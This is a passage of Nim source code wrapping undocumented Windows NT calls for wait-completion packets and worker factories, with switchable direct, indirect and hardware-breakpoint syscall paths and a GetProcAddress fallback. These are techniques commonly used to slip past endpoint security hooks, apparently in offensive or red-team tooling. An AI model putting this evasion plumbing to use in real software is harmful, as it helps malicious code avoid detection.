    when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      if not syscallTable.hasKey("NtAssociateWaitCompletionPacket"):
        # Fallback to WinAPI using GetProcAddress (syscall not resolved)
        type NtAssociateWaitCompletionPacketProc = proc(WaitCompletionPacketHandle: HANDLE, IoCompletionHandle: HANDLE, TargetObjectHandle: HANDLE, KeyContext: PVOID, ApcContext: PVOID, IoStatus: NTSTATUS, IoStatusInformation: ULONG_PTR, AlreadySignaled: PBOOLEAN): NTSTATUS {.stdcall.}
        let pNtAssociateWaitCompletionPacket = cast[NtAssociateWaitCompletionPacketProc](GetProcAddress(GetModuleHandleA("NTDLL.DLL"), "NtAssociateWaitCompletionPacket"))
        if pNtAssociateWaitCompletionPacket == nil:
          return 0xC0000001'i32
        return pNtAssociateWaitCompletionPacket(WaitCompletionPacketHandle, IoCompletionHandle, TargetObjectHandle, KeyContext, ApcContext, IoStatus, IoStatusInformation, AlreadySignaled)
      let info = syscallTable["NtAssociateWaitCompletionPacket"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall8(info.ssn, hwbpGetFuncAddr("NtAssociateWaitCompletionPacket"),
                       cast[pointer](WaitCompletionPacketHandle),
                       cast[pointer](IoCompletionHandle),
                       cast[pointer](TargetObjectHandle),
                       KeyContext,
                       ApcContext,
                       cast[pointer](IoStatus),
                       cast[pointer](IoStatusInformation),
                       cast[pointer](AlreadySignaled))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      WaitCompletionPacketHandle,
                      IoCompletionHandle,
                      TargetObjectHandle,
                      KeyContext,
                      ApcContext,
                      IoStatus,
                      IoStatusInformation,
                      AlreadySignaled)
    elif USE_DIRECT_SYSCALLS:
      return syscall8(info.ssn,
                     cast[pointer](WaitCompletionPacketHandle),
                     cast[pointer](IoCompletionHandle),
                     cast[pointer](TargetObjectHandle),
                     KeyContext,
                     ApcContext,
                     cast[pointer](IoStatus),
                     cast[pointer](IoStatusInformation),
                     cast[pointer](AlreadySignaled))
    else:
      # Fallback to WinAPI using GetProcAddress
      type NtAssociateWaitCompletionPacketProc = proc(WaitCompletionPacketHandle: HANDLE, IoCompletionHandle: HANDLE, TargetObjectHandle: HANDLE, KeyContext: PVOID, ApcContext: PVOID, IoStatus: NTSTATUS, IoStatusInformation: ULONG_PTR, AlreadySignaled: PBOOLEAN): NTSTATUS {.stdcall.}
      let pNtAssociateWaitCompletionPacket = cast[NtAssociateWaitCompletionPacketProc](GetProcAddress(GetModuleHandleA("NTDLL.DLL"), "NtAssociateWaitCompletionPacket"))
      if pNtAssociateWaitCompletionPacket == nil:
        return 0xC0000001'i32
      return pNtAssociateWaitCompletionPacket(WaitCompletionPacketHandle, IoCompletionHandle, TargetObjectHandle, KeyContext, ApcContext, IoStatus, IoStatusInformation, AlreadySignaled)

#═══════════════════════════════════════════════════════════════
# WORKER FACTORY SYSCALLS (outside syscall block - always available)
#═══════════════════════════════════════════════════════════════

when USE_WORKER_FACTORY:
  # Import types from workerfactory.nim
  type
    QUERY_WORKERFACTORYINFOCLASS_ENUM = enum
      workerFactoryBasicInformation = 7

    SET_WORKERFACTORYINFOCLASS_ENUM = enum
      workerFactoryThreadMinimum = 4

  proc NtQueryInformationWorkerFactory(
      WorkerFactoryHandle: HANDLE,
      WorkerFactoryInformationClass: QUERY_WORKERFACTORYINFOCLASS_ENUM,
      WorkerFactoryInformation: PVOID,
      WorkerFactoryInformationLength: ULONG,
      ReturnLength: PULONG
  ): NTSTATUS =
    when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      if not syscallTable.hasKey("NtQueryInformationWorkerFactory"):
        # Fallback to WinAPI using GetProcAddress
        type NtQueryInformationWorkerFactoryProc = proc(WorkerFactoryHandle: HANDLE, WorkerFactoryInformationClass: ULONG, WorkerFactoryInformation: PVOID, WorkerFactoryInformationLength: ULONG, ReturnLength: PULONG): NTSTATUS {.stdcall.}
        let pNtQueryInformationWorkerFactory = cast[NtQueryInformationWorkerFactoryProc](GetProcAddress(GetModuleHandleA("NTDLL.DLL"), "NtQueryInformationWorkerFactory"))
        if pNtQueryInformationWorkerFactory == nil:
          return 0xC0000001'i32
        return pNtQueryInformationWorkerFactory(WorkerFactoryHandle, cast[ULONG](WorkerFactoryInformationClass), WorkerFactoryInformation, WorkerFactoryInformationLength, ReturnLength)
      let info = syscallTable["NtQueryInformationWorkerFactory"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall5(info.ssn, hwbpGetFuncAddr("NtQueryInformationWorkerFactory"),
                       cast[pointer](WorkerFactoryHandle),
                       cast[pointer](cast[ULONG](WorkerFactoryInformationClass)),
                       WorkerFactoryInformation,
                       cast[pointer](WorkerFactoryInformationLength),
                       cast[pointer](ReturnLength))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      WorkerFactoryHandle,
                      cast[ULONG](WorkerFactoryInformationClass),
                      WorkerFactoryInformation,
                      WorkerFactoryInformationLength,
                      ReturnLength)
    elif USE_DIRECT_SYSCALLS:
      return syscall5(info.ssn,
                     cast[pointer](WorkerFactoryHandle),
                     cast[pointer](cast[ULONG](WorkerFactoryInformationClass)),
                     WorkerFactoryInformation,
                     cast[pointer](WorkerFactoryInformationLength),
                     cast[pointer](ReturnLength))
    else:
      # Fallback to WinAPI using GetProcAddress
      type NtQueryInformationWorkerFactoryProc = proc(WorkerFactoryHandle: HANDLE, WorkerFactoryInformationClass: ULONG, WorkerFactoryInformation: PVOID, WorkerFactoryInformationLength: ULONG, ReturnLength: PULONG): NTSTATUS {.stdcall.}
      let pNtQueryInformationWorkerFactory = cast[NtQueryInformationWorkerFactoryProc](GetProcAddress(GetModuleHandleA("NTDLL.DLL"), "NtQueryInformationWorkerFactory"))
      if pNtQueryInformationWorkerFactory == nil:
        return 0xC0000001'i32
      return pNtQueryInformationWorkerFactory(WorkerFactoryHandle, cast[ULONG](WorkerFactoryInformationClass), WorkerFactoryInformation, WorkerFactoryInformationLength, ReturnLength)

  proc NtSetInformationWorkerFactory(
      WorkerFactoryHandle: HANDLE,
      WorkerFactoryInformationClass: SET_WORKERFACTORYINFOCLASS_ENUM,
      WorkerFactoryInformation: PVOID,
      WorkerFactoryInformationLength: ULONG
  ): NTSTATUS =
    when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      if not syscallTable.hasKey("NtSetInformationWorkerFactory"):
        # Fallback to WinAPI using GetProcAddress
        type NtSetInformationWorkerFactoryProc = proc(WorkerFactoryHandle: HANDLE, WorkerFactoryInformationClass: ULONG, WorkerFactoryInformation: PVOID, WorkerFactoryInformationLength: ULONG): NTSTATUS {.stdcall.}
        let pNtSetInformationWorkerFactory = cast[NtSetInformationWorkerFactoryProc](GetProcAddress(GetModuleHandleA("NTDLL.DLL"), "NtSetInformationWorkerFactory"))
        if pNtSetInformationWorkerFactory == nil:
          return 0xC0000001'i32
        return pNtSetInformationWorkerFactory(WorkerFactoryHandle, cast[ULONG](WorkerFactoryInformationClass), WorkerFactoryInformation, WorkerFactoryInformationLength)
      let info = syscallTable["NtSetInformationWorkerFactory"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall4(info.ssn, hwbpGetFuncAddr("NtSetInformationWorkerFactory"),
                       cast[pointer](WorkerFactoryHandle),
                       cast[pointer](cast[ULONG](WorkerFactoryInformationClass)),
                       WorkerFactoryInformation,
                       cast[pointer](WorkerFactoryInformationLength))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      WorkerFactoryHandle,
                      cast[ULONG](WorkerFactoryInformationClass),
                      WorkerFactoryInformation,
                      WorkerFactoryInformationLength)
    elif USE_DIRECT_SYSCALLS:
      return syscall4(info.ssn,
                     cast[pointer](WorkerFactoryHandle),
                     cast[pointer](cast[ULONG](WorkerFactoryInformationClass)),
                     WorkerFactoryInformation,
                     cast[pointer](WorkerFactoryInformationLength))
    else:
      # Fallback to WinAPI using GetProcAddress
      type NtSetInformationWorkerFactoryProc = proc(WorkerFactoryHandle: HANDLE, WorkerFactoryInformationClass: ULONG, WorkerFactoryInformation: PVOID, WorkerFactoryInformationLength: ULONG): NTSTATUS {.stdcall.}
      let pNtSetInformationWorkerFactory = cast[NtSetInformationWorkerFactoryProc](GetProcAddress(GetModuleHandleA("NTDLL.DLL"), "NtSetInformationWorkerFactory"))
      if pNtSetInformationWorkerFactory == nil:
        return 0xC0000001'i32
      return pNtSetInformationWorkerFactory(WorkerFactoryHandle, cast[ULONG](WorkerFactoryInformationClass), WorkerFactoryInformation, WorkerFactoryInformationLength)

